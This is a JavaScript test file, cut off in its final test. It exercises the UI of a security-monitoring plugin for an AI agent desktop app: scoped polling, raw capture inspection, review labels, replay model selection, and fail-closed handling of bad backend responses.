import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, existsSync } from 'node:fs';
import vm from 'node:vm';
const file = new URL('../../src/hermes_safeagents/desktop/plugin.js', import.meta.url);
const replayModels = [{ id: 'lite', label: 'D3 Lite' }, { id: 'qev', label: 'QEV' }];
const scoreFixture = (role, id, score, extra = {}) => ({ role, model: { ...(replayModels.find(model => model.id === id) || { id: null, label: 'Unknown model' }), model_file_sha256: 'a'.repeat(64), native_template_sha256: 'b'.repeat(64) }, score, threshold: 0.88, would_flag: null, error: false, time: 1794355200, provisional: true, ...extra });
const replayButton = (h, tree = h.draw()) => h.nodes(tree).find(n => isButton(n, 'Replay pending captures'));
const replaySelector = (h, tree = h.draw()) => h.nodes(tree).find(n => n.type === 'select' && n.props['aria-label'] === 'Replay model');
function chooseReplay(h, model) {
  const selector = replaySelector(h);
  assert.ok(selector, 'explicit Replay model selector exists');
  selector.props.onChange({ target: { value: model } });
  return h.draw();
}
function load(extra = {}) {
  const source = existsSync(file) ? readFileSync(file, 'utf8') : '';
  const context = vm.createContext({ Date, URLSearchParams, TextEncoder, TextDecoder, console, ...extra });
  vm.runInContext(source.replace(/^import[\s\S]*?from ['"][^'"]+['"];?\s*$/gm, '').replace('export default', 'globalThis.plugin ='), context);
  return context;
}
test('activity filters scope and probes, groups call findings without conflating sessions', () => {
  const c = load();
  assert.equal(typeof c.activityRows, 'function');
  const events = [
    { id: 'a', session_id: 's', turn_id: 't', tool_call_id: 'call', source: 'proxy', origin: 'traffic', scores: [scoreFixture('live', 'qev', 0)], would_flag: true, execution: 'not_intercepted' },
    { id: 'b', session_id: 's', turn_id: 't', tool_call_id: 'call', source: 'replay', origin: 'traffic', scores: [scoreFixture('replay', 'lite', 0.9)] },
    { id: 'c', session_id: 'other', turn_id: 't', tool_call_id: 'call', origin: 'traffic' },
    { id: 'd', session_id: null, origin: 'traffic' },
    { id: 'e', session_id: 's', origin: 'verification' },
  ];
  const rows = c.activityRows(events, 's', false, false);
  assert.equal(rows.length, 1);
  assert.equal(rows[0].events.length, 2);
  assert.ok(Array.isArray(rows[0].scores), 'preserve per-model score records');
  assert.equal(rows[0].scores.length, 2);
  assert.equal(rows[0].scores[0].score, 0);
  assert.equal(rows[0].scores[0].model.id, 'qev');
  assert.equal(rows[0].scores[0].role, 'live');
  assert.equal(rows[0].scores[1].score, 0.9);
  assert.equal(rows[0].scores[1].model.id, 'lite');
  assert.equal(rows[0].scores[1].role, 'replay');
  assert.equal('lite' in rows[0], false);
  assert.equal('qev' in rows[0], false);
  assert.equal(rows[0].execution, 'Observed only — not stopped');
  assert.equal(c.activityRows(events, 's', true, false).length, 3);
  assert.equal(c.activityRows(events, 's', true, true).length, 4);
  assert.equal(c.activityRows(events, null, false, true).length, 0);
});

test('native lifecycle updates are one call and do not claim side effects or offer capture actions', () => {
  const c = load();
  const events = [
    { id: 'same', session_id: 's', tool_call_id: 'c', source: 'hermes', status: 'proposed', execution: 'not_confirmed', reviewable: false },
    { id: 'same', session_id: 's', tool_call_id: 'c', source: 'hermes', status: 'completed', execution: 'tool_returned', reviewable: false },
  ];
  const row = c.activityRows(events, 's', false, false)[0];
  assert.equal(row.execution, 'Tool returned');
  assert.equal(row.reviewable.length, 0);
});

// Button text whether children are a string or [icon, text]; buttons are plain <button>s or SDK Buttons.
function childText(n) { const c = n?.props?.children; return typeof c === 'string' ? c : Array.isArray(c) ? c.filter(x => typeof x === 'string').join('') : undefined; }
function isAnyButton(n) { return n?.type === 'Button' || n?.type === 'button'; }
function isButton(n, text) { return (n?.type === 'Button' || n?.type === 'button') && childText(n) === text; }
function harness(initialValues = {}) {
  const state = new Map(), queries = [], calls = [], effects = [], errors = {};
  let slots, cursor, visited;
  const el = (type, props = {}, key) => ({ type, props, key });
  const sdk = { ...Object.fromEntries(['Button', 'Tip', 'Codicon', 'Popover', 'PopoverContent', 'PopoverTrigger', 'ScrollArea'].map(k => [k, k])), CopyButton: function CopyButton(props) { return { type: 'copy-button', props: { label: props.label, text: props.text } }; } };
  const values = { profile: 'default', gateway: 'local', connectionId: 'local', activeSessionId: 'runtime-s', focusedStoredSessionId: 's', focusedSessionOwner: { connectionId: 'local', profile: 'default' }, ...initialValues };
  const host = { state: Object.fromEntries(Object.keys(values).map(k => [k, { get: () => values[k], listen: () => () => {} }])) };
  host.paneVisibility = id => ({ listen: () => () => {}, get: () => id === 'plugin-workspace:llm-usage' || (id === 'plugin-workspace:hermes-safeagents' && !!values.paneVisible) });
  host.revealPane = id => { assert.equal(id, 'plugin-workspace:hermes-safeagents'); values.paneVisible = true; };
  host.openWorkspace = (id, options) => {
    assert.equal(id, 'hermes-safeagents');
    const entry = { area: 'panes', title: options.title, data: { placement: 'main', dock: options.dock }, render: options.render };
    ctx.entries.push(entry); values.paneVisible = true;
    return () => { ctx.entries.splice(ctx.entries.indexOf(entry), 1); values.paneVisible = false; options.onClose?.(); };
  };
  const data = { status: { observed_at: new Date().toISOString(), observation: { state: 'observing' }, counts: {}, components: [] }, events: { events: [{ id: 'capture', session_id: 's', source: 'proxy', tool: 'read', reviewable: true, inspectable: true }], unassociated_count: 2 }, replay: { state: 'idle', available: true, models: replayModels.map(model => ({ ...model })), model: null } };
  const c = load({ ...sdk, host, jsx: el, jsxs: el,
    useValue: atom => { assert.equal(typeof atom.listen, 'function', 'useValue needs a nanostore-compatible atom'); return atom.get(); },
    useState: initial => { const i = cursor++; if (!(i in slots)) slots[i] = typeof initial === 'function' ? initial() : initial; const owned = slots; return [slots[i], next => { owned[i] = typeof next === 'function' ? next(owned[i]) : next; }]; },
    useRef: value => { const i = cursor++; return slots[i] ||= { current: value }; },
    useEffect: (fn, deps) => { const i = cursor++; const old = slots[i]; if (!old || deps.some((v, j) => v !== old.deps[j])) { old?.cleanup?.(); const item = { deps }; slots[i] = item; effects.push(() => { item.cleanup = fn(); }); } },
    useQuery: options => { queries.push(options); return { data: data[options.queryKey.at(-1)], error: errors[options.queryKey.at(-1)] || null, refetch: async () => {} }; },
  });
  // Legacy tests exercise the Details tab; Overview tests pass { paneTab: 'overview' }.
  c.setPaneTab(initialValues.paneTab || 'details');
  const ctx = { entries: [], rest: async (path, options) => { calls.push({ path, options }); return path === '/inspect' ? { content: 'LOCAL RAW SECRET' } : options?.method === 'POST' ? { success: true } : data[path.split('?')[0].slice(1)]; }, register: entry => { ctx.entries.push(entry); if (entry.area === 'statusBar.right') ctx.entry = entry; return () => {}; } };
  function render(node, path = 'root') {
    if (node == null || typeof node !== 'object') return node;
    if (Array.isArray(node)) return node.map((n, i) => render(n, `${path}.${i}`));
    if (typeof node.type === 'function') {
      const id = `${path}:${node.type.name}:${node.key || ''}`;
      visited.add(id);
      if (!state.has(id)) state.set(id, []);
      slots = state.get(id); cursor = 0;
      return render(node.type(node.props), `${id}.out`);
    }
    return { ...node, props: { ...node.props, children: render(node.props.children, `${path}.children`) } };
  }
  function draw() {
    visited = new Set();
    const tree = render([ctx.entry.render(), values.paneVisible ? ctx.entries.find(e => e.area === 'panes')?.render() : null]);
    for (const [id, hooks] of state) if (!visited.has(id)) { hooks.forEach(hook => hook?.cleanup?.()); state.delete(id); }
    while (effects.length) effects.shift()();
    return tree;
  }
  function nodes(tree) { return tree == null || typeof tree !== 'object' ? [] : Array.isArray(tree) ? tree.flatMap(nodes) : [tree, ...nodes(tree.props?.children)]; }
  const open = () => { if (values.paneVisible) return; nodes(draw()).find(n => isAnyButton(n) && n.props['aria-label'] === 'Open Security').props.onClick(); };
  const close = () => { values.paneVisible = false; draw(); };
  return { c, ctx, calls, queries, values, data, errors, host, draw, nodes, open, close };
}
test('unresolved or mismatched owner disables all queries and direct mutation callbacks without REST', async () => {
  for (const owner of [null, 'default', {}, { profile: 'default' }, { connectionId: 'B', profile: 'default' }]) {
    const h = harness(); h.c.plugin.register(h.ctx);
    const callbacks = h.nodes(h.draw()).filter(n => isAnyButton(n) && n.props.onClick && !n.props['aria-label']).map(n => n.props.onClick);
    h.values.focusedSessionOwner = owner;
    h.queries.length = 0;
    const tree = h.draw();
    assert.match(visibleText(tree), /Not covered/);
    assert.ok(h.queries.every(q => q.enabled === false));
    assert.ok(h.nodes(tree).filter(n => ['select', 'input'].includes(n.type)).every(n => n.props.disabled === true));
    for (const q of h.queries) await assert.rejects(q.queryFn(), /scope|owner/i);
    for (const callback of callbacks) await callback();
    assert.equal(h.calls.length, 0);
    assert.equal(h.nodes(tree).some(n => n.type === 'article'), false, 'ignore cached activity');
  }
});

test('single-backend default-profile polling works with public SDK atoms only', async () => {
  const h = harness();
  assert.equal('apiRequestScope' in h.host.state, false);
  h.c.plugin.register(h.ctx); h.draw();
  assert.ok(h.queries.every(q => q.enabled === true));
  for (const resource of ['status', 'events', 'replay']) await h.queries.find(q => q.queryKey.at(-1) === resource).queryFn();
  assert.equal(h.calls.length, 3, 'mocked REST dispatch, not proof of real transport routing');
});

test('missing or mismatching public projections and unsupported profiles make zero REST calls', async () => {
  for (const values of [
    { connectionId: null }, { profile: null },
    { connectionId: 'B' }, { profile: 'other' },
    { profile: 'other', focusedSessionOwner: { connectionId: 'local', profile: 'other' } },
  ]) {
    const h = harness(values); h.c.plugin.register(h.ctx);
    const tree = h.draw();
    assert.match(visibleText(tree), /Not covered/);
    assert.ok(h.queries.every(q => q.enabled === false));
    for (const q of h.queries) await assert.rejects(q.queryFn());
    assert.equal(h.calls.length, 0);
  }
});

test('owner A to B with identical profile and stored session remounts raw and rejects late queries', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  await h.nodes(h.draw()).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  assert.match(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
  let resolve;
  h.ctx.rest = () => new Promise(done => { resolve = done; });
  const read = h.queries[0].queryFn();
  h.values.focusedSessionOwner = { connectionId: 'B', profile: 'default' };
  h.values.connectionId = 'B';
  const tree = h.draw();
  assert.doesNotMatch(JSON.stringify(tree), /LOCAL RAW SECRET/);
  resolve({}); await assert.rejects(read, /scope/i);
  assert.notEqual(JSON.stringify(h.queries[0].queryKey), JSON.stringify(h.queries.at(-4).queryKey));
});
test('query scope includes connection identity rather than only socket status', () => {
  const h = harness({ gateway: 'connected', connectionId: 'wsl-source-one' });
  assert.ok(h.c.currentScope().includes('wsl-source-one'));
  h.values.connectionId = 'another-source';
  assert.equal(h.c.sameScope(['default', 'wsl-source-one', 's', 'connected']), false);
});

test('backend lookup uses durable focused stored session ID, not runtime session ID', async () => {
  const h = harness({ activeSessionId: 'runtime-id', focusedStoredSessionId: 'durable-id' });
  h.c.plugin.register(h.ctx);
  h.draw();
  await h.queries[0].queryFn();
  assert.equal(h.calls[0].path, '/status?session_id=durable-id');
  assert.ok(h.queries[0].queryKey.includes('durable-id'));
});

test('current Session identifier is visible, follows durable focus and exposes full ID in tooltip', () => {
  const h = harness({ focusedStoredSessionId: 'durable-session-identifier' }); h.c.plugin.register(h.ctx);
  const session = () => h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Current session identifier');
  assert.match(visibleText(h.draw()), /Session/);
  assert.equal(session()?.props.children, 'durable-sess…');
  assert.equal(session()?.props.title, 'durable-session-identifier');
  h.values.focusedStoredSessionId = null;
  assert.equal(session()?.props.children, 'None selected');
  assert.equal(h.c.currentScope()[2], null, 'do not fall back to runtime ID on clear');
  h.values.focusedStoredSessionId = 'new-session';
  assert.equal(session()?.props.children, 'new-session');
  assert.equal(h.calls.length, 0, 'identifier needs no extra RPC or REST lookup');
});

test('durable session A to clear to A invalidates pending queries and inspection', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const tree = h.draw();
  let resolveQuery, resolveInspect;
  h.ctx.rest = path => new Promise(done => { if (path === '/inspect') resolveInspect = done; else resolveQuery = done; });
  const query = h.queries[0].queryFn();
  const inspect = h.nodes(tree).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  h.values.focusedStoredSessionId = null; h.draw();
  h.values.focusedStoredSessionId = 's'; h.draw();
  resolveQuery(h.data.status); resolveInspect({ content: 'CLEARED SESSION RAW' });
  await assert.rejects(query, /scope/i); await inspect;
  assert.doesNotMatch(JSON.stringify(h.draw()), /CLEARED SESSION RAW/);
});

test('compact shield reveals a native vertically stacked sidebar pane, not a popup', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const pane = h.ctx.entries.find(e => e.area === 'panes');
  assert.ok(pane, 'register a native pane');
  assert.equal(pane.data.placement, 'main');
  assert.equal(pane.data.dock.pane, 'plugin-workspace:llm-usage');
  assert.equal(pane.data.dock.pos, 'bottom');
  h.close();
  const tree = h.draw();
  assert.equal(h.nodes(tree).some(n => n.type === 'Popover'), false);
  const button = h.nodes(tree).find(n => isAnyButton(n));
  assert.equal(button.props['aria-label'], 'Open Security');
  assert.ok(button.props.style.width <= 24);
  assert.equal(h.nodes(tree).some(n => n.type === 'Codicon' && n.props.name === 'shield'), true);
  assert.equal(h.nodes(tree).find(n => n.type === 'Tip').props.label.includes('Not enabled'), true);
  h.open();
  assert.ok(h.nodes(h.draw()).some(n => n.props?.['aria-label'] === 'Security'));
});

test('chip tooltip uses native label and click toggles pane closed and open', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const chip = () => h.nodes(h.draw()).find(n => isAnyButton(n) && /^(Open|Close) Security$/.test(n.props['aria-label'] || ''));
  assert.equal(chip().props['aria-expanded'], true);
  const tooltip = () => h.nodes(h.draw()).find(n => n.type === 'Tip').props.label;
  assert.equal(tooltip(), 'Security · Observing. Enforcement: Not enabled.');
  assert.doesNotMatch(tooltip(), /(?:Open|Close) sidebar panel/);
  chip().props.onClick();
  assert.equal(h.values.paneVisible, false);
  assert.equal(h.ctx.entries.filter(e => e.area === 'panes').length, 0);
  chip().props.onClick();
  assert.equal(h.values.paneVisible, true);
  assert.equal(h.ctx.entries.filter(e => e.area === 'panes').length, 1);
  assert.equal(chip().props['aria-expanded'], true);
});

test('native status chip opens scoped polling panel, raw capture stays local and native calls are not reviewable', async () => {
  const h = harness();
  assert.equal(h.c.plugin?.id, 'hermes-safeagents');
  h.c.plugin.register(h.ctx);
  assert.equal(h.ctx.entry.area, 'statusBar.right');
  h.close();
  let tree = h.draw();
  assert.equal(h.nodes(tree).some(n => n.props?.['aria-label'] === 'Security'), false);
  h.open();
  tree = h.draw();
  assert.equal(h.nodes(tree).some(n => n.props?.['aria-label'] === 'Security'), true);
  assert.ok(h.queries.every(q => q.refetchInterval >= 3000));
  assert.ok(h.queries.every(q => q.queryKey.includes('default') && q.queryKey.includes('local') && q.queryKey.includes('s')));
  assert.equal(h.calls.length, 0);
  const inspect = h.nodes(tree).find(n => isButton(n, 'Inspect raw capture'));
  await inspect.props.onClick();
  tree = h.draw();
  assert.match(JSON.stringify(tree), /LOCAL RAW SECRET/);
  assert.equal(h.calls[0].path, '/inspect');
  assert.equal(h.calls[0].options.body.id, 'capture');
  assert.equal(h.calls[0].options.body.include_content, true);
  h.values.focusedStoredSessionId = 'other';
  tree = h.draw();
  assert.doesNotMatch(JSON.stringify(tree), /LOCAL RAW SECRET/);
  h.values.focusedStoredSessionId = 's';
  h.data.events.events[0].inspectable = false;
  tree = h.draw();
  assert.equal(h.nodes(tree).some(n => isButton(n, 'Inspect raw capture')), false);
});

test('review buttons write labels only to reviewable captures and replay requires an explicit model', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.open();
  let tree = h.draw();
  const authorized = h.nodes(tree).find(n => isButton(n, 'Expected'));
  assert.ok(authorized, 'capture review control exists');
  await authorized.props.onClick();
  assert.equal(h.calls[0].path, '/label');
  assert.equal(h.calls[0].options.body.id, 'capture');
  assert.equal(h.calls[0].options.body.value, 'authorized');
  tree = h.draw();
  const selector = replaySelector(h, tree);
  assert.ok(selector, 'user must choose a backend-listed model');
  assert.equal(selector.props.value, '', 'do not select a default');
  assert.equal(selector.props.disabled, false);
  assert.deepEqual(h.nodes(selector).filter(n => n.type === 'option').map(n => n.props.value), ['', 'lite', 'qev']);
  assert.equal(replayButton(h, tree).props.disabled, true);
  const retainedReplay = replayButton(h, tree).props.onClick;
  await retainedReplay();
  assert.equal(h.calls.filter(x => x.path === '/replay').length, 0, 'no choice means no POST');
  for (const model of ['lite', 'qev']) {
    tree = chooseReplay(h, model);
    assert.equal(replayButton(h, tree).props.disabled, false);
    await retainedReplay();
    const call = h.calls.at(-1);
    assert.equal(call.path, '/replay');
    assert.equal(call.options.method, 'POST');
    assert.deepEqual(JSON.parse(JSON.stringify(call.options.body)), { model });
  }
  h.data.replay = { ...h.data.replay, state: 'running', model: 'qev', detail: 'Evaluating pending captures' };
  tree = h.draw();
  assert.equal(replayButton(h, tree).props.disabled, true);
  assert.equal(replaySelector(h, tree).props.disabled, true);
  assert.match(JSON.stringify(tree), /Evaluating pending captures/);
  h.data.replay = { ...h.data.replay, state: 'failed', exit_code: 7, detail: 'Judge unavailable' };
  tree = h.draw();
  assert.match(JSON.stringify(tree), /exit 7/);
  assert.match(JSON.stringify(tree), /Judge unavailable/);
  h.data.events.events[0].reviewable = false;
  tree = h.draw();
  assert.equal(h.nodes(tree).some(n => isButton(n, 'Expected')), false);
});

test('incompatible replay schemas fail closed with restart guidance even for retained callbacks', async () => {
  const invalid = [
    { state: 'idle' },
    { state: 'idle', available: true, model: null, models: null },
    { state: 'idle', available: true, model: null, models: [] },
    { state: 'idle', available: true, model: null, models: [{ id: 'other', label: 'Untrusted model' }] },
    { state: 'idle', available: true, model: null, models: [{ id: 'lite', label: 'D3 Lite' }, { id: 'other', label: 'Untrusted model' }] },
    { state: 'idle', available: true, model: null, models: [{ id: 'lite' }] },
    { state: 'idle', available: true, model: null, models: [null] },
    { state: 'idle', available: true, model: null, models: [replayModels[0], replayModels[0]] },
    { state: 'idle', available: true, model: 'other', models: replayModels },
  ];
  for (const response of invalid) {
    const h = harness(); h.c.plugin.register(h.ctx);
    chooseReplay(h, 'lite');
    const retained = replayButton(h).props.onClick;
    const retainedSelect = replaySelector(h).props.onChange;
    h.data.replay = response;
    const tree = h.draw();
    assert.equal(replayButton(h, tree).props.disabled, true, JSON.stringify(response));
    assert.equal(replaySelector(h, tree).props.disabled, true);
    assert.match(visibleText(tree), /Replay status failed: Invalid replay response/);
    assert.match(visibleText(tree), /restart.*backend/i);
    await retained(); retainedSelect({ target: { value: 'qev' } }); await retained();
    assert.equal(h.calls.length, 0, 'never POST to an old or malformed backend');
    await assert.rejects(h.queries.filter(q => q.queryKey.at(-1) === 'replay').at(-1).queryFn(), /Invalid replay response/);
  }
});

test('replay availability and current owner/error guards also reject retained model actions', async () => {
  for (const failure of ['unavailable', 'running', 'replay-store', 'replay-error', 'status-error', 'status-stale', 'owner-change']) {
    const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
    const retained = replayButton(h).props.onClick;
    const retainedSelect = replaySelector(h).props.onChange;
    if (failure === 'unavailable') h.data.replay.available = false;
    if (failure === 'running') { h.data.replay.state = 'running'; h.data.replay.model = 'lite'; }
    if (failure === 'replay-store') h.data.status.subsystems = { replay: { healthy: false } };
    if (failure === 'replay-error') h.errors.replay = new Error('Replay offline');
    if (failure === 'status-error') h.errors.status = new Error('Status offline');
    if (failure === 'status-stale') h.data.status.observed_at = 0;
    if (failure === 'owner-change') h.values.focusedSessionOwner = { connectionId: 'other', profile: 'default' };
    const tree = h.draw();
    assert.equal(replayButton(h, tree).props.disabled, true, failure);
    assert.equal(replaySelector(h, tree).props.disabled, true, failure);
    retainedSelect({ target: { value: 'qev' } });
    await retained();
    assert.equal(h.calls.length, 0, failure);
    if (failure !== 'owner-change') assert.equal(replaySelector(h).props.value, 'lite', 'disabled retained selector cannot change the choice');
  }
});

test('only backend-listed models can be selected, and clearing a choice disables replay again', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.replay.models = [replayModels[0]];
  let tree = h.draw();
  assert.deepEqual(h.nodes(replaySelector(h, tree)).filter(n => n.type === 'option').map(n => n.props.value), ['', 'lite']);
  tree = chooseReplay(h, 'qev');
  assert.equal(replayButton(h, tree).props.disabled, true);
  await replayButton(h, tree).props.onClick();
  tree = chooseReplay(h, 'lite');
  assert.equal(replayButton(h, tree).props.disabled, false);
  h.data.replay.models = [replayModels[1]];
  tree = h.draw();
  assert.equal(replayButton(h, tree).props.disabled, true, 'a removed model is no longer dispatchable');
  await replayButton(h, tree).props.onClick();
  tree = chooseReplay(h, 'qev');
  assert.equal(replayButton(h, tree).props.disabled, false);
  tree = chooseReplay(h, '');
  assert.equal(replayButton(h, tree).props.disabled, true);
  await replayButton(h, tree).props.onClick();
  assert.equal(h.calls.length, 0);
});

test('replay progress uses the dispatched/job model rather than the next selector choice', async () => {
  const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
  const retained = replayButton(h).props.onClick;
  const retainedSelect = replaySelector(h).props.onChange;
  let resolve;
  h.ctx.rest = (path, options) => { h.calls.push({ path, options }); return new Promise(done => { resolve = done; }); };
  const request = retained();
  const starting = h.draw();
  assert.match(visibleText(starting), /Replay: starting · D3 Lite/);
  assert.equal(replaySelector(h, starting).props.disabled, true);
  retainedSelect({ target: { value: 'qev' } });
  await retained();
  assert.equal(h.calls.length, 1, 'no duplicate dispatch or retained selector change during startup');
  assert.equal(h.calls[0].options.body.model, 'lite');
  assert.equal(replaySelector(h).props.value, 'lite');
  h.data.replay = { ...h.data.replay, state: 'running', model: 'lite' };
  resolve({ ...h.data.replay }); await request;
  assert.match(visibleText(h.draw()), /Replay: running · D3 Lite/);
  h.data.replay.state = 'succeeded';
  const finished = chooseReplay(h, 'qev');
  assert.equal(replaySelector(h, finished).props.value, 'qev');
  assert.match(visibleText(finished), /Replay: succeeded · D3 Lite/);
  h.data.replay = { ...h.data.replay, state: 'running', model: 'qev' };
  assert.match(visibleText(h.draw()), /Replay: running · QEV/);
  h.data.replay.model = null;
  assert.match(visibleText(h.draw()), /Replay: running · Unknown model/);
});

test('backend Unix timestamps are interpreted as seconds and event times remain readable', () => {
  const c = load();
  const status = { observed_at: now / 1000, observation: { state: 'observing' }, components: [{ healthy: true }] };
  assert.equal(c.coverageView(status, null, now).label, 'Observing');
  assert.equal(c.coverageView(status, null, now).stale, false);
  assert.equal(c.displayTime(now / 1000), new Date(now).toLocaleString());
  assert.equal(c.displayTime('not-a-date'), 'Unknown');
  assert.equal(c.displayTime(0), new Date(0).toLocaleString());
});

test('delayed query responses never populate a cache key for the previous host scope', async () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.draw();
  let resolve;
  h.ctx.rest = () => new Promise(done => { resolve = done; });
  const read = h.queries[0].queryFn();
  h.values.gateway = 'remote';
  resolve({ observed_at: now / 1000 });
  await assert.rejects(read, /scope changed/i);
});

test('raw is cleared on close and late inspect cannot reveal content after host changes', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.open();
  let tree = h.draw();
  await h.nodes(tree).find(n => isButton(n, 'Inspect raw capture')).props.onClick();
  tree = h.draw();
  assert.match(JSON.stringify(tree), /LOCAL RAW SECRET/);
  h.close();
  tree = h.draw();
  h.open();
  tree = h.draw();
  assert.doesNotMatch(JSON.stringify(tree), /LOCAL RAW SECRET/);
  let resolve;
  h.ctx.rest = () => new Promise(done => { resolve = done; });
  const inspect = h.nodes(tree).find(n => isButton(n, 'Inspect raw capture')).props.onClick();
  h.values.profile = 'other'; h.draw();
  resolve({ content: 'LATE PRIVATE CONTENT' }); await inspect;
  assert.doesNotMatch(JSON.stringify(h.draw()), /LATE PRIVATE CONTENT/);
});

test('poll endpoints preserve current scope, all-session and verification defaults', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.open();
  let tree = h.draw();
  for (const resource of ['status', 'events', 'replay']) await h.queries.find(q => q.queryKey.at(-1) === resource).queryFn();
  assert.equal(h.calls[0].path, '/status?session_id=s');
  let params = new URLSearchParams(h.calls[1].path.split('?')[1]);
  assert.equal(params.get('all_sessions'), 'false');
  assert.equal(params.get('include_probes'), 'false');
  assert.equal(params.get('limit'), '50');
  h.nodes(tree).find(n => n.type === 'select' && n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
  tree = h.draw();
  h.nodes(tree).find(n => n.type === 'input').props.onChange({ target: { checked: true } });
  h.draw();
  await h.queries.filter(q => q.queryKey.at(-1) === 'events').at(-1).queryFn();
  params = new URLSearchParams(h.calls.at(-1).path.split('?')[1]);
  assert.equal(params.get('all_sessions'), 'true');
  assert.equal(params.get('include_probes'), 'true');
});

test('empty activity is not confused with backend failure and action errors remain visible', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.open();
  h.data.events.events = [];
  assert.match(JSON.stringify(h.draw()), /No activity in this scope/);
  h.errors.events = new Error('offline');
  const failed = JSON.stringify(h.draw());
  assert.match(failed, /Activity request failed: offline/);
  assert.doesNotMatch(failed, /No activity in this scope/);
  delete h.errors.events;
  h.data.events.events = [{ id: 'capture', session_id: 's', reviewable: true, inspectable: true }];
  h.ctx.rest = async () => { throw new Error('service rejected action'); };
  chooseReplay(h, 'lite');
  for (const [button, message] of [['Expected', 'Review failed'], ['Inspect raw capture', 'Inspect failed'], ['Replay pending captures', 'Replay start failed']]) {
    await h.nodes(h.draw()).find(n => isButton(n, button)).props.onClick();
    assert.match(JSON.stringify(h.draw()), new RegExp(message));
  }
});

// Native <details> retains its children in the DOM but hides them until opened.
// The Details tab folds health and diagnostics: tests reading them open every fold first.
function openAll(tree) {
  for (const node of (function walk(t) { return t == null || typeof t !== 'object' ? [] : Array.isArray(t) ? t.flatMap(walk) : [t, ...walk(t.props?.children)]; })(tree)) if (node.type === 'details') node.props.open = true;
  return tree;
}
// Opens only the Details summary fold; the full per-component Diagnostics list inside stays closed.
function openFold(tree) {
  for (const node of (function walk(t) { return t == null || typeof t !== 'object' ? [] : Array.isArray(t) ? t.flatMap(walk) : [t, ...walk(t.props?.children)]; })(tree)) if (node.type === 'details' && node.props['aria-label'] === 'Diagnostics & exact wording') node.props.open = true;
  return tree;
}
function visibleText(tree) {
  if (tree == null) return '';
  if (typeof tree !== 'object') return String(tree);
  if (Array.isArray(tree)) return tree.map(visibleText).join(' ');
  const children = tree.props?.children;
  if (tree.type === 'details' && !tree.props.open) {
    return visibleText([children].flat().find(n => n?.type === 'summary'));
  }
  return visibleText(children);
}

const sixLayers = [
  { id: 'observation', label: 'Observation', state: 'ok', word: 'Watching', detail: 'Hermes model traffic through the SafeAgents proxy' },
  { id: 'guard', label: 'Guard · SafeAgents', state: 'ok', word: 'Verified', detail: 'Log-only · current managed run' },
  { id: 'judge', label: 'Judge', state: 'ok', word: 'D3 Lite · Ready', detail: 'threshold 0.88 (provisional)' },
  { id: 'scanner', label: 'Scanner', state: 'ok', word: 'On', detail: 'atif-scan checks and plugin self-protection' },
  { id: 'evidence', label: 'Evidence', state: 'unknown', word: 'Unknown', detail: 'No evidence recorded.' },
  { id: 'enforcement', label: 'Enforcement', state: 'off', word: 'Off · log-only', detail: 'This pane adds no blocking path' },
];
test('the Details layers card draws the same layers and words as the Overview, from the backend', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.overview = { ...overviewFixture(), layers: sixLayers };
  const nodes = h.nodes(h.draw());
  const card = nodes.find(n => n.props?.['aria-label'] === 'Status overview');
  assert.ok(card, 'a compact visual status group');
  for (const layer of sixLayers) assert.ok(h.nodes(card).some(n => n.props?.['aria-label'] === `${layer.label}: ${layer.word}`), layer.id);
  assert.match(visibleText(card), /Hermes model traffic through the SafeAgents proxy/);
  assert.match(visibleText(h.draw()), /Observation only · Hermes handles approvals/);
  delete h.data.overview;
  const fallback = h.nodes(h.draw()).find(n => n.props?.['aria-label'] === 'Status overview');
  assert.match(visibleText(fallback), /Coverage\s+Layer details appear once the overview loads\s+Observing/, 'without the overview: only the status coverage word');
});

test('status summary uses quiet unboxed values with explicit observation and enforcement meanings', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.status.observation = { state: 'not_covered', provider: 'last-provider', detail: 'Provider routing diagnostic' };
  h.data.status.components = [{ id: 'proxy', label: 'Proxy', healthy: false, detail: 'Connection refused diagnostic' }];
  h.data.status.counts = { traffic_captures: 12, verification_captures: 3, replay_attempts: 4, label_events: 5 };
  const tree = h.draw(), nodes = h.nodes(tree), text = visibleText(openFold(tree));
  assert.ok(nodes.some(n => n.type === 'h3' && n.props.children === 'Protection layers'));
  assert.equal(nodes.some(n => n.type === 'h3' && n.props.children === 'Coverage'), false);
  const state = nodes.find(n => n.type === 'span' && n.props.children === 'Not covered');
  assert.ok(state, 'coverage word');
  assert.equal(state.props.style.border, undefined);
  assert.equal(state.props.style.background, undefined);
  assert.equal(nodes.some(n => n.type === 'h2' && n.props.children === 'Security'), false, 'native pane already supplies the title');
  for (const label of ['Coverage', 'Not covered', 'Judge captures', '12', 'Verification', '3', 'Replay', '4', 'Reviews', '5', 'Proxy', 'Unavailable']) assert.ok(text.includes(label), label);
  const diagnostics = nodes.filter(n => n.type === 'details' && visibleText(n).includes('Diagnostics')).at(-1); // the inner list
  assert.ok(diagnostics, 'diagnostics are expandable');
  assert.doesNotMatch(text, /Connection refused diagnostic|Provider routing diagnostic|last-provider/);
  openAll(diagnostics);
  assert.match(visibleText(diagnostics), /Connection refused diagnostic/);
  assert.match(visibleText(diagnostics), /Provider routing diagnostic/);
  assert.match(visibleText(diagnostics), /last-provider/);
  assert.match(text, /Observation only · Hermes handles approvals/);
  const grid = nodes.find(n => n.props?.['aria-label'] === 'Capture counts');
  assert.equal(grid.props.style.gridTemplateColumns, 'repeat(4, minmax(0, 1fr))');
});

test('activity scores retain actual QEV-live/Lite-replay identities while outcomes and review stay separate', () => {
